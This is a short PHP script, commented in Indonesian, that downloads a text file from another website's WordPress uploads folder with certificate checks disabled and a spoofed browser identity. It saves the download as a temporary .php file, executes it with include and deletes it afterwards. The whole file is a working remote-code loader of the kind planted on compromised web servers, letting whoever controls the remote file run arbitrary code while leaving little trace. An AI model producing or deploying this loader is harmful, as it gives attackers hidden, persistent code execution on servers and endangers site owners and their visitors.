<?php
ini_set('display_errors', 1);
error_reporting(E_ALL);
header('Content-Type: text/html; charset=UTF-8');

function get_contents($url) {
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
    curl_setopt($ch, CURLOPT_USERAGENT, "Mozilla/5.0 (Windows NT 6.1; rv:32.0) Gecko/20100101 Firefox/32.0");
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);

    $result = curl_exec($ch);

    if ($result === false) {
        curl_close($ch);
        return false;
    }

    curl_close($ch);
    return $result;
}

$url = 'https://drama.bru.ac.th/wp-content/uploads/auto.txt';
$content = get_contents($url);

if ($content === false) {
    http_response_code(404);
    echo "Gagal memuat konten.";
    exit;
}

// Fix: bikin path manual, gak pakai tempnam()
$tmpFile = sys_get_temp_dir() . '/artikel_' . uniqid() . '.php';
file_put_contents($tmpFile, $content);

if (file_exists($tmpFile)) {
    include $tmpFile;
    unlink($tmpFile); // hapus setelah selesai
} else {
    echo "Gagal membuat temp file.";
}
?>